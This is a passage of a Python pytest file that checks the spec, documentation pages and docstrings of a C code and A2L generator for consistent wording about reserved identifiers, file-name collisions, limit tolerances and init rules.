_MEMBER = re.compile(r"Of\s+the\s+pairs\s+of\s+identifiers,\s+the\s+member\s+is\s+the\s+one")
_A_TEMPLATE_MAY = re.compile(r"with\s+the\s+example\s+templates\s+\(a\s+template\s+may\s+name\s+it")
_EVERY_PAIR = re.compile(r"relaxes\s+every\s+other\s+pair")


def _name_collision_homes() -> dict[str, tuple[str, tuple[re.Pattern[str], ...]]]:
    """Each home of what ``name-collision`` asks of a generated file's name, with the text it
    says it in and the claims it is the home of."""
    everything = (_LIBRARY, _EXTERNAL, _CASE, _DEVICE)
    return {
        "SPEC 3.1": (_between(SPEC, "### 3.1 ", "### 3.2 "), (_DEVICE,)),
        "SPEC 3.2": (
            _between(SPEC, "### 3.2 ", "### 3.3 "),
            (*everything, _DOT_SLASH, _A_TEMPLATE_MAY),
        ),
        "SPEC 4": (
            _between(SPEC, "## 4 Consistency checks", "### 4.1 "),
            (*everything, _DOT_SLASH, _LEAD, _MEMBER),
        ),
        "SPEC 5.1": (
            _between(SPEC, "### 5.1 ", "### 5.2 "),
            (_LIBRARY, _EXTERNAL_TYPES, _CASE, _DEVICE),
        ),
        "docs/consistency_checks.rst": (
            flattened(CONSISTENCY_CHECKS),
            (*everything, _DOT_SLASH, _LEAD),
        ),
        "docs/generated_artefacts.rst": (
            flattened(PAGES["docs/generated_artefacts.rst"]),
            (*everything, _TEMPLATES, _DOT_SLASH, _EVERY_PAIR),
        ),
        "docs/file_formats/component.rst": (
            flattened(PAGES["docs/file_formats/component.rst"]),
            everything,
        ),
        "docs/file_formats/project.rst": (
            flattened(PAGES["docs/file_formats/project.rst"]),
            (_DEVICE,),
        ),
    }


class TestWhatNameCollisionAsksOfAGeneratedFilesName:
    """8:I2 and 17:M9: a component's header, ``<name>.h``, stands in for a header of the C library
    or an external type's wherever the include path finds it first, and a name Windows keeps for
    a device is one a system may not hold a file under. Each home says the half it is the home
    of, so a reader of one is not left to find the other in another."""

    @pytest.mark.parametrize("home", sorted(_name_collision_homes()))
    def test_each_home_says_what_it_is_the_home_of(self, home: str) -> None:
        text, claims = _name_collision_homes()[home]
        for claim in claims:
            assert claim.search(text), f"{home} no longer says {claim.pattern!r}"

    def test_the_registry_says_a_file_name_may_be_one_a_system_keeps(self) -> None:
        description = CHECKS["name-collision"].description
        assert "collide in the same c namespace or file name" in description
        assert description.endswith("or a generated file's name is one a system keeps")


_FILE_SCOPE_UNDERSCORE = re.compile(r"file scope[^.]*?(?:beginning|starting) with an underscore")
_C_LIBRARY = re.compile(r"C library declares with external linkage|name of the C library")
_DDDS_OWN = re.compile(r"double underscore[^.]*?(?:DDD's own|of its own|DDD keeps)")
_NOT_CS = re.compile(r"not C's|not c's|rather than c's|rather than of c")
_RELIED_ON = re.compile(r"scale macros[^.]*?include guard")
_EXTERNAL_KEYWORD = re.compile(r"external type's name[^.]*?keyword")
_SIZE_T = re.compile(r"size_t`{1,2} from `{1,2}<stddef\.h>")
_OWN_SCOPE = re.compile(
    r"structure member, a scalar type, a component and a project are held to what [cC] reserves "
    r"wherever"
)
_FUTURE = re.compile(r"future directions")
_DECLARED_TWICE = re.compile(
    r"a source including (?:the library's|its) header beside (?:a|the) "
    r"generated one meets declared twice"
)
_ERRNO_EVERYWHERE = re.compile(r"`{1,2}errno`{1,2} is refused wherever it is written")
_MINGW_DEFINES_ERRNO = re.compile(
    r"MinGW's headers, which the generated header includes, define it[^.]*?stops the generated "
    r"header itself"
)
_MEMBER_MACRO = re.compile(
    r"macro of the C library that takes no arguments[^.]*?left to the project"
)
_ANY_USE = re.compile(
    r"(?:begins|beginning|starting) with two underscores, or with one(?: underscore)? and a "
    r"capital"
)
_OLD_READING = re.compile(
    r"(?:C11 7\.1\.3 reserves for the implementation|reserved for the implementation by C11 "
    r"7\.1\.3|families the C standard reserves for the implementation everywhere)[^.]*?double "
    r"underscore"
)
"""The reading the homes gave of C11 7.1.3 before 7:M10, a double underscore anywhere called c's."""


def _reserved_identifier_homes() -> dict[str, tuple[str, tuple[re.Pattern[str], ...]]]:
    """Each home of what ``reserved-identifier`` refuses, with the text it says it in and the
    claims it is the home of."""
    return {
        "SPEC 3.7": (
            _between(SPEC, "### 3.7 ", "### 3.8 "),
            (re.compile(r"holds to the C keywords alone"), _SIZE_T),
        ),
        "SPEC 4": (
            _between(SPEC, "## 4 Consistency checks", "### 4.1 "),
            (
                re.compile(r"by the scopes of C11 7\.1\.3, or one DDD keeps for itself"),
                _ANY_USE,
                _FILE_SCOPE_UNDERSCORE,
                _C_LIBRARY,
                re.compile(r"meets declared twice"),
                re.compile(r"may declare as a macro instead"),
                re.compile(r"Annex K"),
                _FUTURE,
                _OWN_SCOPE,
                re.compile(r"no identifier at the file scope of the generated C"),
                _MEMBER_MACRO,
                re.compile(r"C reserves it only where the macro's header is included"),
                _ERRNO_EVERYWHERE,
                _MINGW_DEFINES_ERRNO,
                re.compile(r"a scalar type reaches no generated header \(\[section 3\.3\.1\.1\]"),
                re.compile(r"Data objects, structures, enums, enumerators and constants share"),
                _DDDS_OWN,
                _NOT_CS,
                _RELIED_ON,
                re.compile(r"`Speed__raw` is refused, for that reason"),
                _EXTERNAL_KEYWORD,
                _SIZE_T,
                re.compile(r"sets are fixed by the standard"),
                re.compile(r"as above; not to `display_identifier`"),
            ),
        ),
        "docs/consistency_checks.rst": (
            flattened(CONSISTENCY_CHECKS),
            (
                re.compile(r"by the scopes of C11 7\.1\.3, or one DDD keeps for itself"),
                _ANY_USE,
                _FILE_SCOPE_UNDERSCORE,
                re.compile(r"which a variable, a structure, an enum, an enumerator and a constant"),
                _C_LIBRARY,
                _DECLARED_TWICE,
                _FUTURE,
                _OWN_SCOPE,
                _MEMBER_MACRO,
                _ERRNO_EVERYWHERE,
                _MINGW_DEFINES_ERRNO,
                _DDDS_OWN,
                _NOT_CS,
                _RELIED_ON,
                _EXTERNAL_KEYWORD,
                _SIZE_T,
            ),
        ),
        "docs/faq.rst": (
            flattened(PAGES["docs/faq.rst"]),
            (
                re.compile(r"nor one DDD keeps for itself"),
                _FILE_SCOPE_UNDERSCORE,
                _C_LIBRARY,
                _DECLARED_TWICE,
                _DDDS_OWN,
                _NOT_CS,
                re.compile(r"``<name>__FACTOR`` among them, rely on it"),
            ),
        ),
        "docs/file_formats/types.rst": (
            flattened(PAGES["docs/file_formats/types.rst"]),
            (
                re.compile(r"refuses it only as a c keyword"),
                _SIZE_T,
                _FILE_SCOPE_UNDERSCORE,
                _C_LIBRARY,
                _DDDS_OWN,
                re.compile(r"already applied to variable and enum names applies to it unchanged"),
                re.compile(r"A scalar type is no typedef, so it is held to the rest alone"),
                _EXTERNAL_KEYWORD,
            ),
        ),
        "docs/file_formats/variable_definition.rst": (
            flattened(PAGES["docs/file_formats/variable_definition.rst"]),
            (_FILE_SCOPE_UNDERSCORE, _C_LIBRARY, _DDDS_OWN),
        ),
        "docs/templates.rst": (
            flattened(PAGES["docs/templates.rst"]),
            (
                _DDDS_OWN,
                _NOT_CS,
                re.compile(r"every name the generated c declares for a project"),
                re.compile(r"``Valve__Hub`` would take the guard of ``Valve_Hub``"),
            ),
        ),
        "examples/templates/_macros.jinja2": (
            flattened((ROOT / "examples" / "templates" / "_macros.jinja2").read_text("utf-8")),
            (_DDDS_OWN, re.compile(r"every name the generated C declares for a project")),
        ),
        "docs/developer_documentation.rst": (
            flattened(PAGES["docs/developer_documentation.rst"]),
            (re.compile(r"the names and headers of the C library"),),
        ),
    }


class TestWhatReservedIdentifierRefusesByWhereANameIsWritten:
    """1:M3, 7:M10 and 6:M11: each home of ``reserved-identifier`` says C11 7.1.3's reading by
    scope - a leading underscore and a name of the C library refused at file scope, a member, a
    component and a project held to what c reserves everywhere, an external type's name to the
    keywords - and says that a double underscore further in is DDD's own rule, not c's."""

    @pytest.mark.parametrize("home", sorted(_reserved_identifier_homes()))
    def test_each_home_says_what_it_is_the_home_of(self, home: str) -> None:
        text, claims = _reserved_identifier_homes()[home]
        for claim in claims:
            assert claim.search(text), f"{home} no longer says {claim.pattern!r}"

    @pytest.mark.parametrize("home", sorted(_reserved_identifier_homes()))
    def test_no_home_calls_a_double_underscore_anywhere_c_s(self, home: str) -> None:
        text, _ = _reserved_identifier_homes()[home]
        assert not _OLD_READING.search(text), home

    def test_the_registry_says_who_keeps_a_name(self) -> None:
        description = CHECKS["reserved-identifier"].description
        assert "one c reserves where it is written for the implementation or its library" in (
            description
        )
        assert description.endswith(
            "or one holding a double underscore, which DDD keeps for the names it generates"
        )

    def test_the_guard_the_templates_page_names_is_the_one_both_names_take(self) -> None:
        """The page says ``Valve__Hub`` would take ``Valve_Hub``'s guard: measured here."""
        from ddd.backends.c.literals import component_guard

        assert component_guard("Valve__Hub") == component_guard("Valve_Hub")


class TestTheDocstringsOfReservedIdentifierSayWhoKeepsAName:
    """Each sentence of a docstring that states what ``reserved-identifier`` refuses, pinned by its
    claim: the module's, its judges', its tables', and the analysis's."""

    @staticmethod
    def said(doc: str | None) -> str:
        return flattened(doc or "")

    def test_the_module_says_c11_reserves_by_scope_and_ddd_keeps_one_family(self) -> None:
        said = self.said(reserved_module.__doc__)
        assert "as C11 7.1.3 reserves by scope" in said
        assert re.search(r"at file scope, which a project's objects, structures, enums", said)
        assert "which C11 reserves for any use" in said
        assert "DDD keeps one family of its own wherever a name is written" in said

    def test_the_library_s_table_says_what_it_holds_and_why(self) -> None:
        source = flattened(Path(reserved_module.__file__ or "").read_text(encoding="utf-8"))
        assert "The names C11's library declares with external linkage" in source
        assert "either as a macro or with external linkage" in source
        assert "Neither Annex K's functions" in source
        assert "redeclared as different kind of symbol" in source
        assert "not at file scope alone with the C library's names" in source
        assert "``errno`` is ``<errno.h>``'s and stays a project's own risk" not in source
        assert "and refused wherever a name is written, not at file scope alone" in source
        assert "glibc's ``(*__errno_location ())`` and MinGW's ``(*_errno())``" in source
        assert "on MinGW the generated header's own includes define it" in source
        assert "Every other macro of the C library that takes no arguments stays a" in source
        assert "the macro expanding where the member is declared" in source

    def test_the_judges_say_who_keeps_a_name_and_where(self) -> None:
        by_c = self.said(reserved_module.reserved_by_c.__doc__)
        assert "At file scope, unless ``file_scope`` is false" in by_c
        assert "A structure member, a scalar type, a component and a project are at no" in by_c
        assert "a scalar type's name reaches no generated c" in by_c
        assert "``errno`` (:data:`STDDEF_NAMES` says why)" in by_c
        either = self.said(reserved_module.is_reserved_identifier.__doc__)
        assert "The double underscore is DDD's own rule, not c's" in either
        assert "``Valve__Hub`` would share the guard of ``Valve_Hub``" in either
        assert "held to :data:`C_KEYWORDS` alone" in either

    def test_the_analysis_says_whose_words_a_finding_takes(self) -> None:
        said = self.said(_Analysis._reserved_name.__doc__)
        assert "in the words of whoever keeps it from a project: c, or DDD" in said
        member = self.said(_Analysis._check_member_names.__doc__)
        assert "but away from file scope" in member
        assert "``_speed`` and ``time`` are a member's to take" in member
        assert "c reserves in every scope once its header is included" in member
        assert "as a member's name it is left to the project" in member
        assert "``errno`` is refused all the same" in member
        assert "MinGW's own includes of the generated header define" in member


class TestTheDocstringsOfTheNameChecksSayWhatTheyAsk:
    """Each sentence of a docstring that states what ``name-collision`` asks of a generated file's
    name, pinned by its claim: the analysis's, the judges' and the module's of the device names."""

    @staticmethod
    def said(doc: str | None) -> str:
        return flattened(doc or "")

    def test_the_check_of_a_components_name_says_what_it_asks(self) -> None:
        said = self.said(_Analysis._check_component_names.__doc__)
        assert "C11_HEADER_NAMES" in said
        assert re.search(r"external\s+type\s+is\s+included\s+from", said)
        assert re.search(r"leading\s+``\./``\s+ignored", said)
        assert "device_named" in said
        assert "``<name>.h``" in said

    def test_the_device_check_says_which_files_are_named_after_the_name(self) -> None:
        said = self.said(_Analysis._device_name.__doc__)
        assert "header of a component, and the a2l of a project" in said
        assert "Windows 11 makes a plain file of it" in said
        assert "an older Windows does not" in said

    def test_the_judges_of_the_headers_say_what_they_judge(self) -> None:
        library = self.said(names_a_c_library_header.__doc__)
        assert "without regard to case" in library
        assert "C11_HEADER_NAMES" in library
        key = self.said(external_header_key.__doc__)
        assert re.search(r"leading\s+``\./``", key)
        assert "a bare name is one with no directory" in key
        assert "angle brackets" in key
        module = self.said(reserved_module.__doc__)
        assert "C11_HEADER_NAMES" in module

    def test_the_header_names_say_what_they_are(self) -> None:
        source = flattened(Path(reserved_module.__file__ or "").read_text(encoding="utf-8"))
        assert "The 29 standard headers of C11 (its clause 7.1.2)" in source
        assert "takes the generated ``Signal.h`` for ``<signal.h>``" in source
        assert "Windows's, macOS's by default" in source

    def test_the_module_of_the_names_files_cannot_hold_lists_its_users(self) -> None:
        source = flattened(Path(file_names_module.__file__ or "").read_text(encoding="utf-8"))
        assert "by the check of a component's and a project's name (``name-collision``)" in source
        assert "of the name of a component and of a project, whose headers and a2l file" in source


class TestEveryHomeOfTheLimitsRulesSaysThem:
    """18:M5 and 8:M8, pinned by claim in each home: a limit is held to an integer's raw end
    exactly, and limits stated beside a conversion whose derived ones are not finite take it."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_4_holds_a_limit_to_an_integers_raw_end_exactly(self) -> None:
        entry = self.said(SPEC.split("- `limits-out-of-range`:")[1].split("\n- `")[0])
        assert "under the identity, and an end of an enum's span, an enumerator's value" in entry
        assert "computed nothing and are compared exactly" in entry
        assert "an enum of 0 .. 3 a `max` of 3.000000001 past its span" in entry
        assert "is one count past its storage" in entry
        assert "Any other end allows a relative tolerance of 1e-11" in entry

    def test_the_reference_row_holds_a_limit_to_an_integers_raw_end_exactly(self) -> None:
        row = CONSISTENCY_CHECKS.split("* - ``limits-out-of-range``")[1].split("\n   * - ")[0]
        said = self.said(row)
        assert "is held to its raw ends exactly, and an enum to the span of its" in said
        assert "since nothing was computed" in said
        assert "is one count past it" in said
        assert "Any other end allows a relative tolerance of 1e-11" in said

    def test_spec_3_takes_the_pair_where_limits_are_stated_beside_it(self) -> None:
        paragraph = self.said(
            SPEC.split("Derived limits are the raw range pushed through")[1].split("\n\n")[0]
        )
        assert "unless limits are stated in the same place" in paragraph
        assert "stated ones are what the object resolves to" in paragraph
        assert "`float64` in `degF`" in paragraph
        assert "Each place is asked on its own" in paragraph
        assert "leaves its limits to another states them too" in paragraph

    def test_the_conversions_page_says_both_rules(self) -> None:
        page = self.said(PAGES["docs/file_formats/conversions.rst"])
        assert "a ``float64`` under any factor whose magnitude is above 1 has no finite end" in page
        assert "unless ``limits`` are stated beside it, and those are then what the object" in page
        assert "The raw ends of an integer datatype under the identity are the exception" in page
        assert "so a limit is held to them exactly" in page
        assert "and so are the ends of an enum's span, its least and greatest enumerator" in page

    def test_the_pages_of_the_fixes_say_where_the_rule_applies(self) -> None:
        editor = self.said(EDITOR_INTEGRATION)
        assert "have to stay finite where the declaration states none" in editor
        assert "under a factor of two into a declaration stating no limits" in editor
        guide = self.said(GUI_GUIDE)
        assert "under a factor of two where the declaration states no limits" in guide
        developer = self.said(PAGES["docs/developer_documentation.rst"])
        assert "that are not finite on a declaration stating none of its own" in developer

    def test_the_docstrings_say_where_the_rule_applies(self) -> None:
        declaration = self.said(_Analysis._limits_stay_finite.__doc__)
        assert "where the declaration states no limits of its own" in declaration
        assert "a declaration stating them is taken" in declaration
        assert "A declaration leaving them to another is still asked" in declaration
        assert "each taken where it states limits of its own" in self.said(
            _Analysis._refuse_infinite_type_limits.__doc__
        )
        assert "where the definition states none" in self.said(definition_problem.__doc__)
        assert "states its own datatype and conversion and no limits" in self.said(
            objects_module._refused_by_the_analysis.__doc__
        )
        type_entry = self.said(type_problem.__doc__)
        assert "for a scalar type stating no limits" in type_entry
        assert "Stated limits are what the type fixes, and are finite" in type_entry
        assert "unless the place writing it states limits" in self.said(
            derived_range_is_finite.__doc__
        )
        assert "It names the remedy, since there is one: limits stated beside the pair" in (
            self.said(infinite_limits_message.__doc__)
        )
        assert infinite_limits_message(Datatype.FLOAT64).endswith("; state finite limits beside it")
        assert "stating no limits, loads and is refused at its conversion" in self.said(
            type_plans_module.set_key.__doc__
        )

    def test_the_docstrings_say_an_integers_raw_end_is_held_exactly(self) -> None:
        fit = self.said(_Analysis._check_limits_fit.__doc__)
        assert "so a limit is held to it exactly" in fit
        assert "or an enumerator's value at an end of an enumeration's span" in fit
        held = self.said(_range_held.__doc__)
        assert "An enumeration's span in the whole numbers its least and greatest" in held
        assert "holds a limit to it exactly, as to an integer's raw end" in held
        assert "gives the same span as floats, the limits a dictionary carries" in held
        tolerance = self.said(is_below.__doc__)
        assert "from disagreeing about which computed values are equal" in tolerance
        assert "computed nothing, and nor did an enumeration's span, and the analysis" in tolerance


class TestEveryHomeOfTheNarrowedToleranceSaysIt:
    """7:M8, and the derived end carried with it from 1:M4, pinned by claim in each home: the
    tolerance is 1e-11, the bound of rounding a derived end outward at twelve digits, which the
    three narrowings of 7:M8 exceed, and a derived end is weighed on the largest term of the sum
    that computed it."""

    SAID: ClassVar[dict[str, tuple[str, ...]]] = {
        "SPEC.md": (
            "Any other end allows a relative tolerance of 1e-11, taken of the largest term of the "
            "sum that computed it - the raw end times the factor, or the offset - and of the "
            "limit, so a limit spelled exactly at the edge of a floating point range is not "
            "refused for rounding, nor a limit of 0 that a raw end and an offset cancel to: a "
            "`sint8` under "
            "factor `0.7` and offset `-88.9` computes a top of `-1.4e-14`, and a `max` of 0 is on "
            "it.",
            "The two ends are compared with the relative tolerance of `limits-out-of-range` "
            "([section 4](#4-consistency-checks)), 1e-11 of the larger end or of the larger of the "
            "two terms the conversion adds up to either end, a stated end included - its "
            "offset, and the end less that offset - because most limits are derived",
            "nor is one stating the round number an end a sum cancels near stands for, `0.001` "
            "where a `uint16` under factor `0.1` and offset `-6553.499` computes "
            "`0.0010000000002037268`;",
            "and an end whose digits run past twelve, which this version keeps whole, is not "
            "narrowing the twelve digit decimal nearest it that a baseline archived before carries "
            "([section 3.3](#33-data-object-definition)).",
            "The tolerance is never less than a unit of the larger end's twelfth digit, twice the "
            "most such an end lies from that decimal. A `uint32` whose `max` goes from 4294967295 "
            "to 4294967291 is `narrowed-limits`, as is a `float64` whose `max` goes from 1000000 "
            "to 999999.9995.",
        ),
        "docs/consistency_checks.rst": (
            "Any other end allows a relative tolerance of 1e-11, taken of the largest term of the "
            "sum that computed it - the raw end times the factor, or the offset - and of the "
            "limit, so a limit at the edge of a scaled or a floating point range is not refused "
            "for rounding, a limit of 0 that a raw end and an offset cancel to among them.",
            "The ends are compared with the relative tolerance of ``limits-out-of-range``, 1e-11 "
            "of the larger end or of the larger of the two terms the conversion adds up to either "
            "end, a stated one included: its offset, and the end less that offset. Most limits are "
            "derived,",
            "nor is one writing the round number an end a sum cancels near stands for, ``0.001`` "
            "for ``0.0010000000002037268``,",
            "nor is an end this version keeps whole narrowing the twelve digit decimal nearest it "
            "that an older baseline carries. A ``uint32`` whose ``max`` goes from 4294967295 to "
            "4294967291 is ``narrowed-limits``.",
        ),
        "docs/file_formats/conversions.rst": (
            "are compared against the derived range with a relative tolerance of 1e-11, taken of "
            "the largest term of the sum that derived the end - the raw end times the factor, or "
            "the offset - and of the limit, so a limit copied out of an a2l an earlier version "
            "wrote is not reported as off the range, nor a limit of 0 that a raw end and an offset "
            "cancel to.",
        ),
    }

    @pytest.mark.parametrize("page", sorted(SAID))
    def test_the_page_says_it(self, page: str) -> None:
        said = flattened(SPEC if page == "SPEC.md" else PAGES[page])
        for phrase in self.SAID[page]:
            assert phrase in said, f"{page} no longer says: {phrase!r}"

    def test_the_published_tolerance_is_the_one_the_code_weighs_with(self) -> None:
        """A changed constant reaches every page that states it, or this fails."""
        tolerance = f"{RELATIVE_TOLERANCE:g}"
        for text in (SPEC, CONSISTENCY_CHECKS, PAGES["docs/file_formats/conversions.rst"]):
            assert f"a relative tolerance of {tolerance}," in flattened(text)
        for text in (SPEC, CONSISTENCY_CHECKS):
            assert f"{tolerance} of the larger" in flattened(text)

    def test_the_conversions_say_it(self) -> None:
        source = flattened(Path(inspect.getsourcefile(is_below) or "").read_text(encoding="utf-8"))
        for claim in (
            "How close two physical values have to be before the difference is the arithmetic's: "
            f"{RELATIVE_TOLERANCE:g} of the larger, which one unit in its twelfth significant "
            "digit never exceeds.",
            "At least twice the gap between an end whose digits run past "
            ":data:`SIGNIFICANT_DIGITS`, which this version keeps whole (:func:`_derived_end`), "
            "and the same end as a dictionary archived before holds it, rounded to the nearest "
            "twelve digit decimal, half a unit of that digit away at most: such a baseline still "
            "compares clean.",
            "Decision 8.3 has an end round outward, a unit at most; this version keeps it whole "
            "(R84).",
            "The tail of the arithmetic and the float a decimal literal parses to are far less.",
            "Narrow enough that a limit narrowed by 9.3e-10 of it, a ``uint32``'s top of "
            "4294967295 lowered to 4294967291, or by 5e-10, a ``float64``'s 1000000 lowered to "
            "999999.9995, is a different number, which neither was at the 1e-9 this was.",
        ):
            assert claim in source, claim
        below = flattened(is_below.__doc__ or "")
        for claim in (
            "``scale`` is the largest term of the sum a conversion computes one of the two numbers "
            "as, whether it computed that number or somebody stated it (:func:`largest_term`), "
            "which the tolerance is taken of as well as of the two: a sum that cancels keeps the "
            "rounding of its terms, which a tolerance taken of the sum, near zero, absorbs none "
            "of.",
            "``limits-out-of-range`` gives a derived end's, :func:`reads_outside` an init "
            "reading's, and a comparison of two deliveries the larger of the two ends' it weighs, "
            "stated or derived.",
        ):
            assert claim in below, claim
        assert "the tolerance taken of ``scale`` as well, as :func:`is_below` takes it." in (
            flattened(is_above.__doc__ or "")
        )
        term = flattened(conversion_module.largest_term.__doc__ or "")
        for claim in (
            "The magnitude of the largest term of the sum ``conversion`` computes ``value`` as: "
            "under a linear conversion the count times the factor, which is ``value`` less the "
            "offset, or the offset; under any other, which sums nothing, ``value`` itself.",
            "What a tolerance taken of ``value`` alone misses where the sum cancels "
            "(:func:`is_below`): ``sint8`` under factor 0.7 and offset -88.9 derives a top of "
            "``-1.4210854715202004e-14``, the tail of terms near 88.9, and 3 counts under factor "
            "0.7 and offset -2.1 read ``-4.440892098500626e-16``.",
            "Taken of the largest term, the tolerance stays under one raw step, the factor, while "
            "the count, the value and the offset, each in steps of the factor, stay under 1e11 in "
            "magnitude, and spans a whole step past that.",
        ):
            assert claim in term, claim
        assert (
            "Weighed by :func:`is_below` and :func:`is_above`, with :data:`RELATIVE_TOLERANCE` "
            "taken of the magnitudes that produce the reading - the count times the factor, the "
            "offset - and of the limit, not of the reading alone (:func:`largest_term`), as "
            "``limits-out-of-range`` weighs a derived end."
        ) in flattened(reads_outside.__doc__ or "")

    def test_the_conversion_module_says_what_its_variants_answer(self) -> None:
        said = flattened(conversion_module.__doc__ or "")
        for claim in (
            "each one answers two questions: ``to_physical``, the physical value a raw value "
            "stands for, and ``describe``, a short phrase naming the rule.",
            "They share no base class, because the variants are pydantic models whose only "
            "shared state is their tag: inheritance would put a ``kind`` field where each "
            "variant needs its own literal.",
        ):
            assert claim in said, claim
        assert "to_raw" not in said
        assert "Protocol" not in said

    def test_two_locations_do_not_order(self) -> None:
        """Only the place of a ``json-syntax`` finding has a line, the others none, so an order
        over the fields raises where such a pair meets and orders the rest by accident: none is
        stated, and sorting is by a key."""
        where = Path("a.ddd.json")
        syntax = diagnostics_module.Location(where, "x", 3, 1)
        plain = diagnostics_module.Location(where, "x")
        other = diagnostics_module.Location(Path("b.ddd.json"), "x")
        with pytest.raises(TypeError):
            plain < other  # type: ignore[operator]  # noqa: B015
        with pytest.raises(TypeError):
            sorted([syntax, plain])  # type: ignore[type-var]
        assert sorted([syntax, plain], key=lambda found: found.line or 0) == [plain, syntax]

    def test_the_comparison_says_it(self) -> None:
        """The comment above the two weighings, its markers read away."""
        source = Path(inspect.getsourcefile(compare_module) or "").read_text(encoding="utf-8")
        said = flattened(re.sub(r"^\s*# ?", "", source, flags=re.MULTILINE))
        assert (
            "The tolerance is also taken, as the analysis takes it, of the larger of the two terms "
            "the conversion adds up to an end, a stated end included, and of the larger of the two "
            "sides' terms: a ``uint16`` under factor 0.1 and offset -6553.499 computes a top "
            "of 0.0010000000002037268, and a candidate stating the 0.001 that conversion means is "
            "not narrowing it."
        ) in said

    def test_the_analysis_says_it(self) -> None:
        fit = flattened(_Analysis._check_limits_fit.__doc__ or "")
        for claim in (
            "so a limit is held to it exactly: a relative tolerance is 1.8e8 counts wide at the "
            "top of a ``uint64``.",
            "Only an end the conversion computed went through a float, and is weighed with the "
            "tolerance the arithmetic needs, taken of the largest term of the sum that computed it "
            "as well (:func:`~ddd.models.largest_term`), as an init's reading is: ``sint8`` under "
            "factor 0.7 and offset -88.9 derives a top of ``-1.4210854715202004e-14``, and a "
            "``max`` of 0 is on it.",
        ):
            assert claim in fit, claim


class TestEveryHomeOfTheInitRulesSaysThem:
    """5:M17 and the axis half of 1:M4, pinned by claim in each home: a truth value and a number
    are two spellings, each its own datatype's, and the points an axis states rise strictly."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    def test_spec_3_says_how_a_boolean_and_a_number_are_written(self) -> None:
        paragraph = self.said(SPEC.split("The C column is the ISO spelling")[1].split("\n\n")[0])
        assert "`1.0` is a number written with a fraction, which no truth value is" in paragraph
        assert "Every other datatype's initial value is a number, never `true` or `false`" in (
            paragraph
        )
        assert "`1U` or `1.0F`, that the description never wrote" in paragraph

    def test_spec_3_says_the_points_of_an_axis_rise(self) -> None:
        bullet = self.said(SPEC.split("- `init` is a scalar or a nested list")[1].split("\n- `")[0])
        assert "On an `axis` the points the `init` states **must** rise strictly" in bullet
        assert "The rule is DDD's own, for the interpolation that searches an axis's" in bullet
        assert "the A2L DDD writes states no `MONOTONY` for an axis, and the rule claims" in bullet
        assert "nothing about what a calibration tool assumes without one" in bullet
        assert "ASAP2 describes" not in bullet
        assert "under a negative `factor` rising points read as falling values" in bullet
        assert "a scalar fills every point with one value, which does not rise once there" in bullet
        assert "an axis stating no `init` states no points to weigh" in bullet

    def test_spec_4_lists_both_rules_under_init_invalid(self) -> None:
        entry = self.said(SPEC.split("- `init-invalid`:")[1].split("\n- `")[0])
        assert "written other than `true`, `false`, `1` or `0` - `1.0` among them" in entry
        assert "or another datatype's as `true` or `false`" in entry
        assert "the points an axis's initial value states do not rise strictly" in entry

    def test_the_reference_row_lists_both_rules(self) -> None:
        row = CONSISTENCY_CHECKS.split("* - ``init-invalid``")[1].split("\n   * - ")[0]
        said = self.said(row)
        assert "anything but ``true``, ``false``, ``1`` or ``0`` for a bool, ``1.0`` among" in said
        assert "``true`` or ``false`` for any other datatype" in said
        assert "the points an axis's initialiser states do not rise strictly" in said
        assert "a scalar filling two points or more among them" in said

    def test_the_registry_says_the_points_of_an_axis_rise(self) -> None:
        assert "the points of an axis do not rise" in CHECKS["init-invalid"].description

    def test_the_variable_page_says_both_rules(self) -> None:
        page = self.said(PAGES["docs/file_formats/variable_definition.rst"])
        assert "a ``boolean`` takes ``true``, ``false``, ``1`` or ``0``, and not ``1.0``" in page
        assert "every other datatype takes a number, never ``true`` or ``false``" in page
        assert "The ``init`` states the points lowest first, each above the one before" in page
        assert "for the interpolation that searches them in that order - a rule of DDD's" in page
        assert "the a2l stating no ``MONOTONY`` for an axis" in page
        assert "because a calibration tool and the software's interpolation search" not in page
        assert "points that fall or stand still are ``init-invalid``, and so is a scalar" in page
        assert "They are raw counts, as every ``init`` is" in page

    def test_the_docstrings_say_both_rules(self) -> None:
        init = self.said(_Analysis._check_init.__doc__)
        assert "A truth value and a number are two spellings, each its own datatype's" in init
        assert "``true`` reached the generated c of a ``uint8`` as ``1U``" in init
        assert "``1.0`` passed on a ``boolean`` where it is refused on a ``uint8``" in init
        axis = self.said(_Analysis._check_axis_points.__doc__)
        assert "The rule is DDD's own, for the interpolation that searches an axis's" in axis
        assert "The a2l DDD writes states no ``MONOTONY`` for an axis, and the rule" in axis
        assert "claims nothing about what a calibration tool assumes without one" in axis
        assert "ASAP2 describes" not in axis
        assert "They are weighed raw" in axis
        assert "under a negative factor rising counts read as falling values" in axis
        assert "A scalar fills every point with one value, which does not rise once" in axis
        assert "an axis stating no init states no points to weigh" in axis
        truth = self.said(common_module.init_problem.__doc__)
        assert "``1.0`` being a number written as a fraction, which a truth value is not" in truth
        assert "a truth value as json spells one, ``true`` or ``false``" in self.said(
            _as_written.__doc__
        )

    def test_listed_points_are_compared_only_where_the_storage_holds_them(self) -> None:
        """1:M4: a point the storage does not hold is one mistake, told once; a scalar filling
        every point is a second, told beside it."""
        spec = self.said(SPEC.split("- `init` is a scalar or a nested list")[1].split("\n- `")[0])
        assert (
            "Listed points are compared only where the storage holds every one of them: a point "
            "it does not hold is `init-invalid` already, one mistake and one finding, while a "
            "scalar's fill, which compares no point with another, is told beside it."
        ) in spec
        axis = self.said(_Analysis._check_axis_points.__doc__)
        assert (
            "Listed points are compared only where the storage holds every one of them, as an "
            "init is weighed against its limits only where the storage holds it: a point it does "
            "not hold is ``init-invalid``'s alone, one mistake and one finding."
        ) in axis
        assert (
            "The fill compares no point with another, and is told beside a scalar the storage "
            "does not hold: a second mistake, not the first seen again."
        ) in axis

    def test_the_grid_keeps_the_points_of_an_axis_rising(self) -> None:
        """1:M4 in ``ddd gui``: its values grid refuses a change that would leave the points of an
        axis not rising where they rose before it, in ``init-invalid``'s sentence, and mends an
        axis whose points do not rise a cell at a time, as ``docs/gui.rst`` says."""
        page = self.said(GUI_GUIDE)
        assert (
            "An axis whose points rise, each above the one before it - a cell the file does not "
            "state counting as the zero the startup code makes of it - keeps them rising where its "
            "storage holds every one of them: a cell typed, the cells typed together or a table "
            "pasted that would leave them not rising is refused, in the sentence ``init-invalid`` "
            "reports such points in."
        ) in page
        assert (
            "An axis whose points do not rise, or one holding a point its storage does not hold, "
            "is mended a cell at a time, whatever each cell leaves."
        ) in page
        rule = self.said(common_module.first_fall.__doc__)
